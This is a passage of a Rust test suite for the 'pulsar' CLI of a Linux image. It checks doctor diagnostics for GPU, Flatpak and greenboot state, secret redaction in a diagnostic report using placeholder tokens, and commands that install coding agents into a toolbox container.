fn doctor_a_multiarch_app_is_held_to_gl32_as_well() {
    let mut t = T::new();
    t.stub_gl(&format!("{GL_NV} {GL32_NV}"));
    t.deploy("GL", "c1");
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF, GL32_DEF, &format!("{GL_NV}=c1")]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("warn"), "{o}");
    t.deploy("GL32", "c3");
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF, GL32_DEF, &format!("{GL_NV}=c1"), &format!("{GL32_NV}=c3")]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("ok"), "{o}");
}

// doctor: an app with no GL extension point is not judged
#[test]
fn doctor_an_app_with_no_gl_extension_point_is_not_judged() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.instance("1", "org.example.NoGL", &["org.fedoraproject.Platform.GL.default=x"]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("ok"), "{o}");
}

// doctor: a missing extension names the unit that installs it
#[test]
fn doctor_a_missing_extension_names_the_unit_that_installs_it() {
    let mut t = T::new();
    t.stub_gl("");
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "missing or incomplete"));
    assert!(has(&o, "pulsar-gl-nvidia.service"));
}

// doctor: the vanilla image has no flatpak-gl finding at all
#[test]
fn doctor_the_vanilla_image_has_no_flatpak_gl_finding_at_all() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.set_variant("vanilla");
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.is_empty(), "{o}");
}

// doctor: flatpak-gl never fails the exit code, it only warns
#[test]
fn doctor_flatpak_gl_never_fails_the_exit_code_it_only_warns() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF]);
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
}

// doctor flatpak-gl --notify says so once per stale instance, and again for a new one
#[test]
fn doctor_flatpak_gl_notify_says_so_once_per_stale_instance_and_again_for_a_new_one() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.stub_notify();
    t.deploy("GL", "c1");
    t.instance("111", "com.valvesoftware.Steam", &[GL_DEF]);
    let o = t.run(&["doctor", "flatpak-gl", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    t.run(&["doctor", "flatpak-gl", "--notify"]);
    assert_eq!(line_count(&t.p("notify.log")), 1);
    assert!(file_has(&t.p("notify.log"), "Restart Steam"));
    // a second stale instance is news
    t.instance("222", "com.valvesoftware.Steam", &[GL_DEF]);
    t.run(&["doctor", "flatpak-gl", "--notify"]);
    assert_eq!(line_count(&t.p("notify.log")), 2);
}

// doctor flatpak-gl --notify stays quiet while the extension is still missing
#[test]
fn doctor_flatpak_gl_notify_stays_quiet_while_the_extension_is_still_missing() {
    let mut t = T::new();
    t.stub_gl("");
    t.stub_notify();
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF]);
    let o = t.run(&["doctor", "flatpak-gl", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(read(&t.p("notify.log")).is_empty());
}

// doctor flatpak-gl: GL32 still to land is missing, not a reason to restart
#[test]
fn doctor_flatpak_gl_gl32_still_to_land_is_missing_not_a_reason_to_restart() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.stub_notify();
    t.deploy("GL", "c1");
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF, GL32_DEF, &format!("{GL_NV}=c1")]);
    let o = t.run(&["doctor", "flatpak-gl", "--notify"]);
    assert!(glob("warn*missing or incomplete*", &o.output), "{}", o.output);
    assert!(read(&t.p("notify.log")).is_empty());
}

/// A doctor check out of doctor --json: "<status> <FIELD>"
fn status_and(out: &str, id: &str, field: &str) -> String {
    let v = json(out);
    v["checks"]
        .as_array()
        .cloned()
        .unwrap_or_default()
        .iter()
        .filter(|c| c["id"] == id)
        .map(|c| format!("{} {}", c["status"].as_str().unwrap_or(""), c[field].as_str().unwrap_or("")))
        .collect::<Vec<_>>()
        .join("\n")
}

// doctor: a greenboot that has not run is not a green boot
#[test]
fn doctor_a_greenboot_that_has_not_run_is_not_a_green_boot() {
    let mut t = T::new();
    t.stub_bin(
        "systemctl",
        "#!/bin/sh\ncase \"$*\" in\n    *is-enabled*greenboot*) echo enabled ;;\n    *\"-p Result\"*greenboot*) echo success ;;\n    *\"-p ActiveState\"*greenboot*) echo inactive ;;\n    *) exit 1 ;;\nesac\n",
    );
    let o = t.run(&["doctor", "--json"]);
    let s = status_and(&o.output, "greenboot", "summary");
    assert!(s.starts_with("warn"), "{s}");
    assert!(has(&s, "not finished"));
}

// doctor: a disabled greenboot says rollback is not armed
#[test]
fn doctor_a_disabled_greenboot_says_rollback_is_not_armed() {
    let mut t = T::new();
    t.stub_bin("systemctl", "#!/bin/sh\ncase \"$*\" in *is-enabled*) echo disabled; exit 1 ;; esac\nexit 1\n");
    let o = t.run(&["doctor", "--json"]);
    let s = status_and(&o.output, "greenboot", "detail");
    assert!(s.starts_with("warn"), "{s}");
    assert!(has(&s, "will not be rolled back"));
}

// doctor: a failing flatpak still yields a whole json report
#[test]
fn doctor_a_failing_flatpak_still_yields_a_whole_json_report() {
    let mut t = T::new();
    t.stub_bin("flatpak", "#!/bin/sh\nexit 1\n");
    let o = t.run(&["doctor", "--json"]);
    assert!(json(&o.output)["checks"].as_array().map(|a| a.len()).unwrap_or(0) > 3);
}

// doctor: unreadable deployment status is a warning, not 'no update staged'
#[test]
fn doctor_unreadable_deployment_status_is_a_warning_not_no_update_staged() {
    let mut t = T::new();
    t.stub_bin("rpm-ostree", "#!/bin/sh\nexit 1\n");
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(status_and(&o.output, "updates", "summary"), "warn could not read deployment status");
}

// commands that take no arguments still answer --help
#[test]
fn commands_that_take_no_arguments_still_answer_help() {
    let t = T::new();
    let o = t.run(&["doctor", "--help"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "pulsar doctor"));
}

// doctor: an NVIDIA GPU with no module loaded fails
#[test]
fn doctor_an_nvidia_gpu_with_no_module_loaded_fails() {
    let mut t = T::new();
    t.no_module_nvidia_image();
    t.pci_fixture("0x8086 0x030000\n0x10de 0x030000");
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "nvidia"), "fail");
}

// doctor: the nvidia image on a machine with no NVIDIA GPU warns, and says which image fits
#[test]
fn doctor_the_nvidia_image_on_a_machine_with_no_nvidia_gpu_warns_and_says_which_image_fits() {
    let mut t = T::new();
    t.no_module_nvidia_image();
    // an Intel iGPU and an NVIDIA device that is not a display
    t.pci_fixture("0x8086 0x030000\n0x10de 0x040300");
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "nvidia"), "warn");
    assert!(has(&o.output, "no NVIDIA GPU"));
    assert!(has(&o.output, "ghcr.io/arclight-digital/pulsar:latest"));
}

// doctor: no readable PCI bus keeps the strict reading
#[test]
fn doctor_no_readable_pci_bus_keeps_the_strict_reading() {
    let mut t = T::new();
    t.no_module_nvidia_image();
    let nb = t.ps("no-such-bus");
    t.set("PULSAR_SYS_PCI", &nb);
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "nvidia"), "fail");
}

// doctor: a CDI spec for the running driver is ok and says how to use it
#[test]
fn doctor_a_cdi_spec_for_the_running_driver_is_ok_and_says_how_to_use_it() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "615.71.09", "");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("ok"), "{o}");
    assert!(has(&o, "matches driver 615.71.09"));
    assert!(has(&o, "--device nvidia.com/gpu=all"));
}

// doctor: a CDI spec for another driver is stale, and names the file
#[test]
fn doctor_a_cdi_spec_for_another_driver_is_stale_and_names_the_file() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "610.57.04", "");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "stale"));
    assert!(has(&o, "run-cdi/nvidia.yaml (610.57.04)"));
}

// doctor: a hand-written /etc/cdi spec from an old driver is caught beside a fresh one
#[test]
fn doctor_a_hand_written_etc_cdi_spec_from_an_old_driver_is_caught_beside_a_fresh_one() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "615.71.09", "");
    cdi_spec(&t.p("etc-cdi/nvidia.yaml"), "595.58.03");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "etc-cdi/nvidia.yaml (595.58.03)"));
    assert!(!has(&o, "run-cdi"));
}

// doctor: the libcuda soname is enough when the compat hook is absent
#[test]
fn doctor_the_libcuda_soname_is_enough_when_the_compat_hook_is_absent() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "", "");
    fs::write(t.p("run-cdi/nvidia.yaml"), "kind: nvidia.com/gpu\nmounts:\n  - hostPath: /usr/lib64/libcuda.so.615.71.09\n").unwrap();
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("ok"), "{o}");
}

// doctor: a spec with no readable driver version is stale, not ok
#[test]
fn doctor_a_spec_with_no_readable_driver_version_is_stale_not_ok() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "", "");
    fs::write(t.p("run-cdi/nvidia.yaml"), "kind: nvidia.com/gpu\n").unwrap();
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "no driver version"));
}

// doctor: no CDI spec at all warns with the unit to restart
#[test]
fn doctor_no_cdi_spec_at_all_warns_with_the_unit_to_restart() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "", "");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "no CDI spec"));
    assert!(has(&o, "nvidia-cdi-refresh.service"));
}

// doctor: a non-nvidia CDI spec is not mistaken for the GPU one
#[test]
fn doctor_a_non_nvidia_cdi_spec_is_not_mistaken_for_the_gpu_one() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "", "");
    fs::write(t.p("etc-cdi/fpga.yaml"), "cdiVersion: 0.7.0\nkind: example.com/fpga\n").unwrap();
    let o = t.check_of(&[], "gpu-containers");
    assert!(has(&o, "no CDI spec"), "{o}");
}

// doctor: SELinux blocking container GPU access is reported even with a good spec
#[test]
fn doctor_selinux_blocking_container_gpu_access_is_reported_even_with_a_good_spec() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "615.71.09", "0");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "container_use_xserver_devices"));
}

// doctor: the GPU container check only warns, never fails
#[test]
fn doctor_the_gpu_container_check_only_warns_never_fails() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "610.57.04", "0");
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "gpu-containers"), "warn");
}

// doctor: the GPU container check is silent on vanilla and on pre-toolkit images
#[test]
fn doctor_the_gpu_container_check_is_silent_on_vanilla_and_on_pre_toolkit_images() {
    let mut t = T::new();
    t.stub_cdi("615.71.09", "", "");
    t.set_variant("vanilla");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.is_empty(), "{o}");
    t.stub_cdi("615.71.09", "", "");
    fs::remove_file(t.get("PULSAR_NVIDIA_CTK")).unwrap();
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.is_empty(), "{o}");
}

// doctor: no loaded module leaves the GPU container check to check_nvidia
#[test]
fn doctor_no_loaded_module_leaves_the_gpu_container_check_to_check_nvidia() {
    let mut t = T::new();
    t.stub_cdi("", "", "");
    let o = t.check_of(&[], "gpu-containers");
    assert!(o.is_empty(), "{o}");
}

// report is one JSON document with every section
#[test]
fn report_is_one_json_document_with_every_section() {
    let mut t = T::new();
    t.report_env();
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let v = json(&o.output);
    assert_eq!(v["report"]["schema"], 1);
    for k in ["doctor", "status", "manifest", "units", "journal", "graphics", "flatpak"] {
        assert!(v.get(k).is_some(), "no .{k}");
    }
    assert_eq!(v["units"]["failed_system"], serde_json::json!(["broken.service"]));
    assert_eq!(v["units"]["failed_user"], serde_json::json!(["gamescale-reconcile.service"]));
    assert_eq!(v["status"]["deployments"][0]["version"], "44.1");
    assert_eq!(v["journal"]["system"]["lines"][0]["unit"], "broken.service");
}

// report never reads the journal unbounded or outside the image's units
#[test]
fn report_never_reads_the_journal_unbounded_or_outside_the_images_units() {
    let mut t = T::new();
    t.report_env();
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let log = read(&t.p("journal.log"));
    assert!(!log.is_empty());
    for line in log.strip_suffix('\n').unwrap_or(&log).split('\n') {
        assert!(line.contains("-n 50"), "unbounded journal read: {line}");
        assert!(line.contains("-p warning"), "not filtered by priority: {line}");
        assert!(line.contains(" -b "), "not limited to this boot: {line}");
        assert!(line.contains("pulsar-*"), "no unit filter: {line}");
    }
    assert!(log.contains("-u broken.service"));
    assert!(log.contains("--user-unit gamescale-reconcile.service"));
}

// report --lines bounds the journal, and is capped
#[test]
fn report_lines_bounds_the_journal_and_is_capped() {
    let mut t = T::new();
    t.report_env();
    let o = t.run(&["report", "--lines", "7"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_has(&t.p("journal.log"), "-n 7"));
    assert_ne!(t.run(&["report", "--lines", "100000"]).status, 0);
    assert_ne!(t.run(&["report", "--lines", "lots"]).status, 0);
}

// report redacts the hostname, the user, the home path and secrets
#[test]
fn report_redacts_the_hostname_the_user_the_home_path_and_secrets() {
    let mut t = T::new();
    t.report_env();
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!has(&o.output, &t.get("R_HOST")), "hostname leaked");
    assert!(!has(&o.output, &t.get("R_HOME")), "home path leaked");
    assert!(!has(&o.output, "hunter2"), "token leaked");
    assert!(!has(&o.output, "192.168.1.20"), "address leaked");
    assert!(!has(&o.output, "aa:bb:cc:dd:ee:ff"), "MAC leaked");
    let msg = json(&o.output)["journal"]["system"]["lines"][0]["message"].as_str().unwrap_or("").to_string();
    assert!(has(&msg, "<hostname>"), "{msg}");
    assert!(has(&msg, "~/project"), "{msg}");
    assert!(has(&msg, "token=<redacted>"), "{msg}");
}

fn journal_messages(out: &str) -> String {
    json(out)["journal"]["system"]["lines"]
        .as_array()
        .cloned()
        .unwrap_or_default()
        .iter()
        .map(|l| l["message"].as_str().unwrap_or("null").to_string())
        .collect::<Vec<_>>()
        .join("\n")
}

// report redacts tokens by prefix, bearer credentials, JWTs and email addresses
#[test]
fn report_redacts_tokens_by_prefix_bearer_credentials_jwts_and_email_addresses() {
    let mut t = T::new();
    t.report_messages(&repo().join("tests/fixtures/report-secrets.txt"));
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    for s in [
        "abcDEF1234567890xyz", "dXNlcjpodW50ZXIyaHVudGVy", "ghp_AbCdEf", "github_pat_11ABC", "glpat-AbCd", "sk-ant-api03",
        "xoxb-1234567890", "AKIAIOSFODNN7EXAMPLE", "eyJhbGciOiJIUzI1NiJ9", "jane.doe", "example.co.uk", "tokEN0123456789",
        "wJalrXUtnFEMI", "plainvalue0123", "hunter2hunter2", "s3cretPassw0rd",
    ] {
        assert!(!has(&o.output, s), "leaked: {s}");
    }
    let msgs = journal_messages(&o.output);
    assert!(has(&msgs, "Bearer <redacted>"), "bearer scheme lost: {msgs}");
    assert!(has(&msgs, "mail for <email> bounced"), "{msgs}");
    assert!(has(&msgs, "Authorization: Token <redacted>"), "scheme lost: {msgs}");
    assert!(has(&msgs, "https://deploy:<redacted>@"), "{msgs}");
}

// report keeps what only looks like a secret or an address
#[test]
fn report_keeps_what_only_looks_like_a_secret_or_an_address() {
    let mut t = T::new();
    let keep = repo().join("tests/fixtures/report-keep.txt");
    t.report_messages(&keep);
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let msgs = journal_messages(&o.output);
    let k = read(&keep);
    for line in k.strip_suffix('\n').unwrap_or(&k).split('\n') {
        assert!(has(&msgs, line), "mangled: {line}\n{msgs}");
    }
}

// report carries nothing from the environment
#[test]
fn report_carries_nothing_from_the_environment() {
    let mut t = T::new();
    t.report_env();
    let o = t.run_env(&[("SOME_API_TOKEN", "do-not-print-me-7f3a")], &["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!has(&o.output, "do-not-print-me-7f3a"));
}

// report --text is for people, from the same data
#[test]
fn report_text_is_for_people_from_the_same_data() {
    let mut t = T::new();
    t.report_env();
    let o = t.run(&["report", "--text"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "failed units"));
    assert!(has(&o.output, "broken.service"));
    assert!(!has(&o.output, &t.get("R_HOST")));
    assert!(!o.output.starts_with('{'));
}

// report --help says what is and is not included
#[test]
fn report_help_says_what_is_and_is_not_included() {
    let t = T::new();
    let o = t.run(&["report", "--help"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "Not included"));
    assert!(has(&o.output, "environment variables"));
    assert!(has(&o.output, "Redacted"));
}

// report still reports when a source is missing
#[test]
fn report_still_reports_when_a_source_is_missing() {
    // no rpm-ostree: that section goes null, the rest stand
    let mut t = T::new();
    t.report_env();
    fs::remove_file(t.p("stub/rpm-ostree")).unwrap();
    // the bats case ran with PATH="${STUB}:/usr/bin:/bin"; here the
    // stand-ins and the harmless tools, which have no rpm-ostree either
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(json(&o.output)["units"]["failed_system"].as_array().map(|a| a.len()), Some(1));
}

fn agents_md() -> String {
    repo().join("system_files/usr/share/pulsar/AGENTS.md").to_string_lossy().into_owned()
}

// agent guide prints the guide the image ships
#[test]
fn agent_guide_prints_the_guide_the_image_ships() {
    let t = T::new();
    let o = t.run_env(&[("PULSAR_AGENTS_MD", &agents_md())], &["agent", "guide"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "pulsar doctor --json"));
    assert!(has(&o.output, "toolbox run -c"));
}

// agent guide fails honestly on an image without the guide
#[test]
fn agent_guide_fails_honestly_on_an_image_without_the_guide() {
    let t = T::new();
    let o = t.run_env(&[("PULSAR_AGENTS_MD", &t.ps("nope.md"))], &["agent", "guide"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "no agent guide"));
}

/// whether the CLI's main() (rust/pulsar-cli/src/front.rs) has an arm for
/// a verb: `"verb" =>`, one of `"a" | "verb" =>`, or one with a guard
/// (bats' dispatched(), its grep -E)
fn dispatched(v: &str) -> bool {
    let front = repo_file("rust/pulsar-cli/src/front.rs");
    let re = regex::Regex::new(&format!(
        r#"^        ("[a-z-]+" \| )*"{}"( \| "[a-z-]+")*( if [^=]*)? => "#,
        regex::escape(v)
    ))
    .unwrap();
    front.split('\n').any(|l| re.is_match(l))
}

// the guide names only commands this CLI actually has
#[test]
fn the_guide_names_only_commands_this_cli_actually_has() {
    // every `pulsar <verb>` in it must be a verb the CLI's main()
    // (rust/pulsar-cli/src/front.rs) dispatches, or the first thing it
    // learns is wrong
    let guide = repo_file("system_files/usr/share/pulsar/AGENTS.md");
    // the word after each 'pulsar ', each once and in order
    let mut verbs: Vec<String> = Vec::new();
    let mut rest = guide.as_str();
    while let Some(i) = rest.find("pulsar ") {
        let s = &rest[i + 7..];
        let v: String = s.chars().take_while(|c| c.is_ascii_lowercase() || *c == '-').collect();
        if !v.is_empty() {
            verbs.push(v);
        }
        rest = s;
    }
    verbs.sort();
    verbs.dedup();
    assert!(!verbs.is_empty());
    for v in verbs {
        assert!(dispatched(&v), "AGENTS.md names 'pulsar {v}', which main() does not dispatch");
    }
}

// no coding agent is installed or enabled by the image
#[test]
fn no_coding_agent_is_installed_or_enabled_by_the_image() {
    // no agent's package may appear in either Containerfile
    for f in ["Containerfile", "Containerfile.nvidia"] {
        let text = repo_file(f);
        for p in ["claude-code", "@openai/codex", "gemini-cli", "antigravity", "opencode-ai", "@opencode/cli", "aider-chat", "copilot"] {
            assert!(!text.contains(p), "{f} names {p}");
        }
    }
}

// --help lists report and agent
#[test]
fn help_lists_report_and_agent() {
    let t = T::new();
    let o = t.run(&["--help"]);
    for v in ["pulsar report", "pulsar agent"] {
        assert!(has(&o.output, v), "usage() does not mention {v}");
    }
}

// REGRESSION: report completes when there is no user bus
#[test]
fn regression_report_completes_when_there_is_no_user_bus() {
    let mut t = T::new();
    t.stub_bin("systemctl", "#!/bin/sh\ncase \"$*\" in *--user*) exit 1 ;; esac\nexit 0\n");
    let o = t.run(&["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    // .units is there, and neither null nor false
    let u = &json(&o.output)["units"];
    assert!(!u.is_null() && *u != false, "{}", o.output);
}

/// an agent case's agent_env: None when it skips
fn agent_case() -> Option<T> {
    let mut t = T::new();
    t.agent_env()?;
    Some(t)
}

// agent list shows every agent and installs nothing
#[test]
fn agent_list_shows_every_agent_and_installs_nothing() {
    let Some(t) = agent_case() else { return };
    let o = t.run(&["agent", "list"]);
    assert_eq!(o.status, 0, "{}", o.output);
    for n in ["claude", "codex", "agy", "opencode"] {
        assert!(has(&o.output, n), "{n}");
    }
    // retired rows stay out of the list until one is installed
    assert!(!o.output.split('\n').any(|l| field(l, 1) == "gemini" || field(l, 1) == "aider"));
    // the STATE column, not the prose under the table
    assert!(!o.output.split('\n').any(|l| field(l, 5) == "installed"));
    assert!(has(&o.output, "none is installed by default"));
    assert!(t.toolbox_log().is_empty());
}

// agent, bare, says what the machine gives an agent, in text and JSON
#[test]
fn agent_bare_says_what_the_machine_gives_an_agent_in_text_and_json() {
    let Some(t) = agent_case() else { return };
    // every gated action still silent: guard is off
    write_exec(&t.p("stub/pkcheck"), "#!/bin/sh\nexit 0\n");
    let o = t.run(&["agent"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, &format!("guide    {}", agents_md())), "{}", o.output);
    assert!(has(&o.output, "none installed"));
    assert!(has(&o.output, "guard    off"));
    t.run(&["agent", "add", "claude"]);
    write_exec(&t.p("stub/pkcheck"), "#!/bin/sh\nexit 2\n");
    let o = t.run(&["--json", "agent"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let v = json(&o.output);
    assert_eq!(v["guide"]["present"], true);
    assert_eq!(v["agents"], serde_json::json!([{"name":"claude","command":"claude","install":"installed"}]));
    assert_eq!(v["guard"], "on");
}

// agent add carries no Microsoft-owned default
#[test]
fn agent_add_carries_no_microsoft_owned_default() {
    let Some(t) = agent_case() else { return };
    let o = t.run(&["agent", "list"]);
    assert!(!has(&o.output, "Copilot") && !has(&o.output, "copilot"));
    assert!(!has(&o.output, "GitHub"));
}

// agent add rejects an unknown agent and names the known ones
#[test]
fn agent_add_rejects_an_unknown_agent_and_names_the_known_ones() {
    let Some(t) = agent_case() else { return };
    let o = t.run(&["agent", "add", "definitely-not-an-agent"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "known: claude codex agy opencode"), "{}", o.output);
    assert!(t.toolbox_log().is_empty());
}

// agent add refuses to run as root
#[test]
fn agent_add_refuses_to_run_as_root() {
    let Some(t) = agent_case() else { return };
    if t.run_cmd(&[], &["unshare", "-r", "true"]).status != 0 {
        pulsar_tests::skip("no unprivileged user namespaces");
        return;
    }
    let path = format!("PATH={}", t.path());
    let home = format!("HOME={}", t.get("HOME"));
    let o = t.run_cmd(&[], &["unshare", "-r", "env", &path, &home, &t.pulsar, "agent", "add", "claude"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "so run it without sudo"), "{}", o.output);
    assert!(t.toolbox_log().is_empty());
}

// agent add creates the box, the runtime, the package and a shim
#[test]
fn agent_add_creates_the_box_the_runtime_the_package_and_a_shim() {
    let Some(t) = agent_case() else { return };
    let o = t.run(&["agent", "add", "claude"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let log = t.toolbox_log();
    let home = t.get("HOME");
    assert!(log.contains("toolbox --assumeyes create agents"));
    assert!(log.contains("run -c agents sudo dnf install -y nodejs npm"));
    // the vendor's npm package, into a prefix in $HOME -- never the box's /usr
    assert!(log.contains(&format!(
        "run -c agents npm install -g --prefix {home}/.local/share/pulsar/agents --allow-scripts=@anthropic-ai/claude-code @anthropic-ai/claude-code@latest"
    )));
    let shim = format!("{home}/.local/bin/claude");
    assert!(fs::metadata(&shim).map(|m| std::os::unix::fs::PermissionsExt::mode(&m.permissions()) & 0o111 != 0).unwrap_or(false));
    assert!(file_lines(&shim).iter().any(|l| l == "# pulsar-agent-shim"));
}

// the generated shim is clean POSIX sh
#[test]
fn the_generated_shim_is_clean_posix_sh() {
    let mut t = T::new();
    if t.run_cmd(&[], &["sh", "-c", "command -v shellcheck"]).status != 0 {
        pulsar_tests::skip("shellcheck not installed");
        return;
    }
    if t.agent_env().is_none() {
        return;
    }
    t.run(&["agent", "add", "claude"]);
    t.run(&["agent", "add", "aider"]);
    let home = t.get("HOME");
    let o = t.run_cmd(&[], &["shellcheck", "-s", "sh", &format!("{home}/.local/bin/claude"), &format!("{home}/.local/bin/aider")]);
    assert_eq!(o.status, 0, "{}", o.output);
}

// the shim runs the agent in the box, with its arguments intact
#[test]
fn the_shim_runs_the_agent_in_the_box_with_its_arguments_intact() {
    let Some(t) = agent_case() else { return };
    t.run(&["agent", "add", "codex"]);
    fs::write(t.p("toolbox.log"), "").unwrap();
    let o = t.run_cmd(&[], &[&format!("{}/.local/bin/codex", t.get("HOME")), "--version", "two words"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "real codex --version two words"), "{}", o.output);
    // inside a container the shim runs the binary directly
    if !std::path::Path::new("/run/.containerenv").exists() {
        assert!(t.toolbox_log().contains("toolbox run -c agents env NPM_CONFIG_PREFIX="));
    }
}

// an agent run in the box gets its session's variables, which toolbox doesn't forward: the turn mark and the scratch folder; not the pane's tty, which isn't in the box
#[test]
fn an_agent_run_in_the_box_gets_its_sessions_variables_which_toolbox_doesnt_forward_the_turn_mark_and_the_scratch_folder_not_the_panes_tty_which_isnt_in_the_box() {
    let mut t = T::new();
    if std::path::Path::new("/run/.containerenv").exists() {
        pulsar_tests::skip("inside a container the shim runs the agent directly");
        return;
    }
    if t.agent_env().is_none() {
        return;
    }
    let home = t.get("HOME");
    t.run(&["agent", "add", "codex"]);
    fs::write(t.p("toolbox.log"), "").unwrap();
    let rec = format!("{home}/s/w x.session");
    let scratch = format!("{home}/scratch/w");
    let o = t.run_env(
        &[("PULSAR_SESSION_RECORD", &rec), ("PULSAR_TTY", "/dev/pts/7"), ("PULSAR_SCRATCH", &scratch)],
        &["agent", "run", "codex", "--no-sandbox", "--", "--version"],
    );
    assert_eq!(o.status, 0, "{}", o.output);
    let line = t.toolbox_log().split('\n').filter(|l| l.contains("toolbox run -c agents env ")).collect::<Vec<_>>().join("\n");
    assert!(line.contains(&format!("PULSAR_SESSION_RECORD={rec} ")), "{line}");
    assert!(!line.contains("PULSAR_TTY"), "{line}");
    assert!(line.contains(&format!("PULSAR_SCRATCH={scratch} ")), "{line}");
    // outside a session, nothing extra
    fs::write(t.p("toolbox.log"), "").unwrap();
    let o = t.run(&["agent", "run", "codex", "--no-sandbox", "--", "--version"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!t.toolbox_log().contains("PULSAR_"), "{}", t.toolbox_log());
}

// a second agent reuses the box and the runtime
#[test]
fn a_second_agent_reuses_the_box_and_the_runtime() {
    let Some(t) = agent_case() else { return };
    t.run(&["agent", "add", "claude"]);
    fs::write(t.p("toolbox.log"), "").unwrap();
    let o = t.run(&["agent", "add", "codex"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let log = t.toolbox_log();
    assert!(!log.split('\n').any(|l| l.contains("create") || l.contains("dnf install")), "{log}");
}

// a native install is supported: kept, not reinstalled, and given the guide
#[test]
fn a_native_install_is_supported_kept_not_reinstalled_and_given_the_guide() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    write_exec(std::path::Path::new(&format!("{home}/.local/bin/claude")), "#!/bin/sh\necho mine\n");
    let o = t.run(&["agent", "add", "claude"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "already installed by its own installer"));
    assert!(file_lines(&format!("{home}/.local/bin/claude")).iter().any(|l| l == "echo mine"));
    // the guide still lands where Claude Code reads it
    assert_eq!(readlink(&format!("{home}/.claude/rules/pulsar.md")), agents_md());
    // and no box, runtime or second copy was touched
    assert!(t.toolbox_log().is_empty());
}

// --list marks a native install as native, with its path
#[test]
fn list_marks_a_native_install_as_native_with_its_path() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    write_exec(std::path::Path::new(&format!("{home}/.local/bin/claude")), "#!/bin/sh\necho mine\n");
    let o = t.run(&["agent", "list"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob("*claude*native*", &o.output), "{}", o.output);
    assert!(has(&o.output, &format!("{home}/.local/bin/claude")));
}

// --remove on a native install takes back only the guide link
#[test]
fn remove_on_a_native_install_takes_back_only_the_guide_link() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    write_exec(std::path::Path::new(&format!("{home}/.local/bin/claude")), "#!/bin/sh\necho mine\n");
    t.run(&["agent", "add", "claude"]);
    let o = t.run(&["agent", "remove", "claude"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_lines(&format!("{home}/.local/bin/claude")).iter().any(|l| l == "echo mine"));
